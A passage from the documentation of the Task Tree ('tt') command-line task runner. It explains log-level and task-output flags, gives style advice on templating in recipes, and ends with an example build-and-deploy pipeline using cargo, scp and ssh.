# Show errors and warnings (deprecated features, configuration issues)
tt --log-level warn build

# Show normal execution progress (default)
tt --log-level info build
tt build  # Same as above

# Show detailed diagnostics (variable values, resolved paths, environment details)
tt --log-level debug build

# Show fine-grained execution tracing
tt --log-level trace build
```

**Short Form:**

```bash
tt -L debug build
tt -L trace test
```

**Case Insensitive:**

```bash
tt --log-level INFO build    # Works
tt --log-level Debug test    # Works
tt --log-level TRACE deploy  # Works
```

**Common Use Cases:**

**Debugging Workflows:**
```bash
# See variable substitution and resolved paths
tt --log-level debug deploy production

# See detailed execution steps and internal state
tt --log-level trace build
```

**CI/CD Environments:**
```bash
# Suppress progress messages, show only errors
tt --log-level error build test package

# Minimal output for clean build logs
tt --log-level warn ci
```

**Normal Development:**
```bash
# Default level shows normal execution progress
tt build test
```

**Understanding Log Levels:**

- **FATAL** (least verbose): Only unrecoverable errors that prevent execution
- **ERROR**: Fatal errors plus individual task failures
- **WARN**: Errors plus warnings about deprecated features or configuration issues
- **INFO** (default): Normal execution progress messages
- **DEBUG**: Info plus variable values, resolved paths, environment configuration
- **TRACE** (most verbose): Debug plus fine-grained execution tracing

Log levels are hierarchical - setting a higher verbosity level (e.g., DEBUG) includes all messages from lower levels (FATAL, ERROR, WARN, INFO).

**Note:** The `--log-level` flag controls Task Tree's own diagnostic messages. It does not affect the output of task commands themselves - use `--task-output` to control task subprocess output (see below).

### Task Output Control

Task Tree provides fine-grained control over task subprocess output through the `--task-output` flag. This allows you to control whether tasks display their stdout, stderr, both, or neither, independent of Task Tree's own diagnostic logging.

**Output Modes:**

```bash
# Show both stdout and stderr (default)
tt --task-output all build
tt -O all build
tt build  # Same as above

# Show only stdout, suppress stderr
tt --task-output out build
tt -O out test

# Show only stderr, suppress stdout
tt --task-output err build
tt -O err deploy

# Show stderr only if the task fails (stdout always suppressed)
tt --task-output on-err build
tt -O on-err ci

# Suppress all task output
tt --task-output none build
tt -O none build
```

**Case Insensitive:**

```bash
tt --task-output ALL build    # Works
tt --task-output Out test     # Works
tt --task-output ON-ERR ci    # Works
```

**Common Use Cases:**

**CI/CD Environments:**
```bash
# Suppress task output, show only tasktree diagnostics
tt --log-level info --task-output none build test

# Show errors only if they occur
tt --log-level error --task-output on-err ci
```

**Debugging:**
```bash
# Show only stderr to focus on warnings/errors
tt --task-output err build

# Show everything for full visibility
tt --log-level debug --task-output all build
```

**Clean Build Logs:**
```bash
# Suppress noisy build output, show only tasktree progress
tt --task-output none build package deploy
```

**Task-Level Configuration:**

Tasks can specify their own default output behavior in the recipe file:

```yaml
tasks:
  # Noisy task - suppress output by default
  install-deps:
    task_output: none
    cmd: npm install

  # Let pytest manage its own output - it's already good at that
  test:
    cmd: pytest tests/

  # Don't clutter CI logs with loads of output, unless something goes wrong
  build:
    task_output: on-err
    cmd: cargo build --release
```

**Understanding Output Modes:**

| Mode | Stdout | Stderr | Notes |
|------|--------|--------|-------|
| `all` | ✓ | ✓ | Default behavior, shows everything |
| `out` | ✓ | ✗ | Good for capturing command results |
| `err` | ✗ | ✓ | Focus on warnings and errors |
| `on-err` | ✗ | ✓ (on failure) | Stderr buffered, shown only if task fails |
| `none` | ✗ | ✗ | Silent execution, useful for noisy tasks |

**Override Behavior:**

- Command-line `--task-output` overrides task-level `task_output` settings for all tasks
- Task-level `task_output` applies only if no command-line flag is provided
- Default behavior is `all` if neither is specified

**Important Notes:**

- Task output control is independent of `--log-level` - you can suppress task output while still seeing tasktree diagnostics
- The `on-err` mode buffers stderr in memory and only displays it if the task fails
- Output suppression does not affect the task's execution - files are still created, commands still run
- Task exit codes are always checked regardless of output mode

## Style Notes

These are recommendations, not rules that Task Tree enforces.

### Templates for values, scripts for logic

Templates can do a lot, but that does not mean that they should. As a rule of thumb:

- **Use templates for the values that go into a script**: to fill them in, check them and tidy them up.
- **Use the script's own language for everything after that**: its variables, conditions, loops and functions.

People who read your recipe probably know Bash or Python better than they know Jinja2. A script with little templating in it is also easier to copy into a terminal, and an editor or a linter is more likely to understand it.

For example, this works, but the reader has to separate two languages to see what it does:

```yaml
tasks:
  restart:
    args:
      - environment: { choices: [dev, staging, prod] }
      - dry_run: { type: bool, default: false }
    cmd: |
      {% for service in ["auth", "billing", "gateway"] %}
      {% if arg.dry_run %}
      echo "Would restart {{ service }} in {{ arg.environment }}"
      {% else %}
      ssh {{ arg.environment }}.example.com systemctl restart {{ service }}
      {% endif %}
      {% endfor %}
```

Prefer to put the values into variables at the top, and write the rest as an ordinary script:

```yaml
tasks:
  restart:
    args:
      - environment: { choices: [dev, staging, prod] }
      - dry_run: { type: bool, default: false }
    cmd: |
      environment="{{ arg.environment }}"
      dry_run="{{ arg.dry_run | lower }}"

      for service in auth billing gateway; do
        if [ "$dry_run" = "true" ]; then
          echo "Would restart $service in $environment"
        else
          ssh "$environment.example.com" systemctl restart "$service"
        fi
      done
```

A short command does not need this. `cargo build --profile {{ arg.profile }}` is fine as it is.

### Let the argument do the checking

Give an argument a `type`, `choices`, `min` or `max` instead of checking its value in the script. In the example above, `tt restart production` stops with a list of the valid choices before the command runs, so the script can rely on `environment` being one of them. See [Parameterised Tasks](#parameterised-tasks).

For text that could hold anything, such as a commit message, consider an [exported argument](#exported-arguments). A template puts the text into the script itself, where the shell gives quotes and `$` a special meaning. An exported argument reaches the script as an environment variable, so `"$message"` is used exactly as it was typed.

## Example: Full Build Pipeline

```yaml
imports:
  - file: common/docker.yml
    as: docker

tasks:
  compile:
    desc: Build application binaries
    outputs: [target/release/app]
    task_output: "on-err" # We only care about seeing this if it fails.
    cmd: cargo build --release

  test-unit:
    desc: Run unit tests
    deps: [compile]
    cmd: cargo test

  package:
    desc: Create distribution archive
    deps: [compile]
    outputs: ["dist/app-{{ arg.version }}.tar.gz"]
    args: [version]
    cmd: |
      mkdir -p dist
      tar czf dist/app-{{ arg.version }}.tar.gz \
        target/release/app \
        config/ \
        migrations/

  deploy:
    desc: Deploy to environment
    deps: [package, docker.build-runtime]
    args: [environment, version]
    cmd: |
      scp dist/app-{{ arg.version }}.tar.gz {{ env.DEPLOY_USER }}@{{ arg.environment }}:/opt/
      ssh {{ env.DEPLOY_USER }}@{{ arg.environment }} /opt/deploy.sh {{ arg.version }}

  integration-test:
    desc: Run integration tests against deployed environment
    deps: [deploy]
    args: [environment, version]
    cmd: pytest tests/integration/ --env={{ arg.environment }}
```

Run the full pipeline:

```bash
export DEPLOY_USER=admin
tt integration-test staging version=1.2.3
```

This will:
1. Compile if sources have changed
2. Run unit tests if compilation ran
3. Package if compilation ran or version argument is new
4. Build Docker runtime (from imported file) if needed
5. Deploy if package or Docker image changed
6. Run integration tests (always runs)
